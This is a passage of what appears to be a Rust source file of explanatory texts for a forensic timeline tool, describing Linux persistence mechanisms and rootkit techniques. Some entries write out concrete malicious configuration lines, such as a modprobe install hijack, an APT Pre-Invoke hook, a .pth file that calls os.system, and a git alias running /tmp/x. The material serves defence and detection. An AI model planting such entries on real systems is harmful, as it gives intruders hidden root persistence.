        r#"A line that loads `/tmp/pam_auth.so`, or a new `pam_unix2.so` copied next to the real ones, can accept a secret master password and record everyone else's."#,
    ),
    (
        "ld.so.preload",
        r#"`/etc/ld.so.preload` lists shared libraries the dynamic linker loads into every dynamically linked process before any other. User-mode rootkits use it to hook libc and hide files, processes and connections."#,
        r#"The file does not exist on a normal system. With `/lib/libselinux.so.3` written in it, that library sits inside `ls`, `ps` and `netstat` and removes the attacker's files, processes and connections from what they show."#,
    ),
    (
        "Folder added to the dynamic linker",
        r#"The linker's configuration lists the directories searched for shared libraries. A directory added ahead of the system ones allows a library with a matching name to be loaded in place of the real one."#,
        r#"Installing some software adds its own folder, legitimately. A line with `/var/tmp/lib` lets a file there named like a common library be loaded by every program that asks for it."#,
    ),
    (
        "Kernel module loaded at boot",
        r#"Modules listed in `/etc/modules` or `modules-load.d` are loaded into the kernel at boot. Kernel code runs above root and can hide itself and other artefacts from user-space tools."#,
        r#"Your graphics driver is a kernel module. A rootkit such as Diamorphine is one too: named in `/etc/modules-load.d/`, it loads at every boot and hides its own files and processes."#,
    ),
    (
        "modprobe install command",
        r#"A `modprobe.d` directive that replaces the loading of a module with an arbitrary command. Set on a module the system loads by itself, the command runs as root at boot."#,
        r#"Admins use it with `/bin/false` to block a driver. An attacker uses it on a driver the system always loads: `install usbhid /usr/local/bin/x; /sbin/modprobe --ignore-install usbhid` runs their program, then loads the driver as usual."#,
    ),
    (
        "udev rule that runs a program",
        r#"udev rules react to device events, and `RUN+=` executes a program as root when a device matches. A rule matching a device that is always present runs at every boot."#,
        r#"They are how a USB printer gets set up when you plug it in. A rule that matches the network card, which is always there, runs the attacker's program at every boot as root."#,
    ),
    (
        "Desktop autostart entry",
        r#"`.desktop` files in the XDG autostart directories are launched when a graphical session starts. It is the Linux desktop equivalent of the Windows Startup folder."#,
        r#"A chat client that opens at login has a file here. An attacker's `~/.config/autostart/update-notifier.desktop` with `Exec=/home/ana/.cache/u` starts their program with the desktop."#,
    ),
    (
        "X session script",
        r#"Scripts sourced while an X session starts: system-wide in `Xsession.d`, per user in `~/.xprofile`, `~/.xsession` and `~/.xinitrc`."#,
        r#"Used to set the keyboard layout or start an agent. A line in `~/.xprofile` that launches a program in the background runs at each graphical login."#,
    ),
    (
        "Message-of-the-day script",
        r#"The login banner is generated by executing the scripts in `/etc/update-motd.d`. They run as root at every interactive login, including over SSH."#,
        r#"Ubuntu's "updates available" notice comes from there. A script named `99-sysinfo` that also starts the attacker's program runs as root each time anybody logs in."#,
    ),
    (
        "Network hook script",
        r#"Scripts in the NetworkManager dispatcher, ifupdown and dhclient hook directories are run as root on network events such as an interface coming up."#,
        r#"They update things like the time server after a new connection. A script dropped in `/etc/NetworkManager/dispatcher.d/` runs as root every time the network comes up, so at least once per boot."#,
    ),
    (
        "logrotate script",
        r#"logrotate configurations can contain shell blocks (`postrotate`, `prerotate` and others) that are executed as root when a log is rotated, normally once a day."#,
        r#"The usual command just tells the web server to open a fresh log. An extra line in `/etc/logrotate.d/apache2` starts the attacker's program once a day, as root."#,
    ),
    (
        "Hook of the APT package manager",
        r#"APT configuration can define commands to run before or after package operations. They execute as root each time apt runs, including the daily unattended update."#,
        r#"The system uses hooks to note when it last updated. A file in `/etc/apt/apt.conf.d/` with `APT::Update::Pre-Invoke {"/usr/local/bin/x &";};` runs that program each time the machine checks for updates, which it does daily by itself."#,
    ),
    (
        "dnf or yum plugin",
        r#"dnf and yum load the Python plugins found in their plugin directories every time they run, as root."#,
        r#"Official plugins handle things like subscriptions. A Python file dropped among them runs as root every time anybody installs or updates software."#,
    ),
    (
        "Hook of a git repository",
        r#"Executable scripts in a repository's `hooks` directory are run by git on events such as commit, checkout or merge, as the user running git. On CI servers that is the build account."#,
        r#"Teams use hooks to check code style. A `post-checkout` hook planted in a repository on a build server runs the attacker's commands each time the server fetches the code."#,
    ),
    (
        "git setting that runs a program",
        r#"Several git configuration keys hold a command that git executes: `core.sshCommand`, `core.pager`, `core.fsmonitor`, credential helpers, and aliases that start with `!`."#,
        r#"`core.editor = vim` is the everyday case. `core.pager = /tmp/x` or an alias such as `alias.st = !/tmp/x; git status` runs the attacker's program whenever the developer uses git."#,
    ),
    (
        "Python .pth file",
        r#"Python processes the `.pth` files in `site-packages` at interpreter start-up, and any line beginning with `import` is executed as code. It triggers in every Python process on the host."#,
        r#"Packages use them to add folders to Python's search path. A file `distutils-precedence2.pth` with `import os; os.system("/tmp/x &")` runs that program each time any Python script or tool starts."#,
    ),
    (
        "core_pattern piped to a program",
        r#"When `kernel.core_pattern` starts with a pipe, the kernel executes the named program as root every time a process dumps core."#,
        r#"Ubuntu sends crashes to its error reporter this way. Set to `|/usr/local/bin/c`, that program runs as root at every crash, and a crash is easy to cause on purpose."#,
    ),
    (
        "Kernel helper program",
        r#"`kernel.modprobe` and `kernel.hotplug` are sysctl settings holding the path of a helper the kernel executes as root. Changing the path makes the kernel run another binary."#,
        r#"It should be `/sbin/modprobe`. Changed to `/tmp/m`, the kernel itself runs that file as root the next time it needs a driver."#,
    ),
    (
        "polkit rule that says yes",
        r#"polkit authorises privileged actions requested by unprivileged users. A rule returning `polkit.Result.YES` grants the action without authentication."#,
        r#"Desktops let you connect to Wi-Fi without a password thanks to such a rule. A rule that answers yes to everything for user `ana` gives that account administrator rights without it being in any admin group."#,
    ),
    (
        "Second account with UID 0",
        r#"Linux identifies root by UID 0, not by name. Any account with UID 0 in `/etc/passwd` has full root privileges, and it does not appear in searches for the name `root`."#,
        r#"An account `support` whose number in `/etc/passwd` is 0 has all of root's power, and somebody looking for logins by "root" will not see it."#,
    ),
    (
        "Script or file inside the initramfs",
        r#"The initramfs is the minimal system the kernel runs from memory before the root file system is mounted. Scripts inside it execute as root at every boot, and few tools inspect its contents."#,
        r#"It normally only unlocks and mounts the disk. A script added to it can put the attacker's files back on the real disk at every boot, even after they were found and deleted."#,
    ),
    (
        "Suspicious running process",
        r#"Not a persistence mechanism but an indicator of live execution: a process whose binary has been deleted from disk, or that runs from a temporary directory."#,
        r#"Malware often deletes its own file once started, so there is nothing on disk to scan. A process whose program was `/tmp/.x (deleted)` is exactly that; the entry that brings it back after a reboot is somewhere else in this timeline."#,
    ),
    (
        "File of the persistence surface, deleted or changed",
        r#"A file in a persistence location (cron, systemd, shell start-up files, SSH) that has been deleted or modified, recovered from the file system journal or from an earlier version."#,
        r#"An attacker creates `/etc/cron.d/sync`, uses it for a week and deletes it before leaving. The folder looks clean today; the file system's journal still shows the file was there, and when it was removed."#,
    ),
    (
        "Persistence entry",
        r#"A configuration that makes something execute automatically: at boot, at logon, on a schedule, or when another event occurs."#,
        r#"A legitimate one keeps your antivirus running. A malicious one brings the attacker's program back after every reboot, which is why finding and removing all of them matters."#,
    ),
];
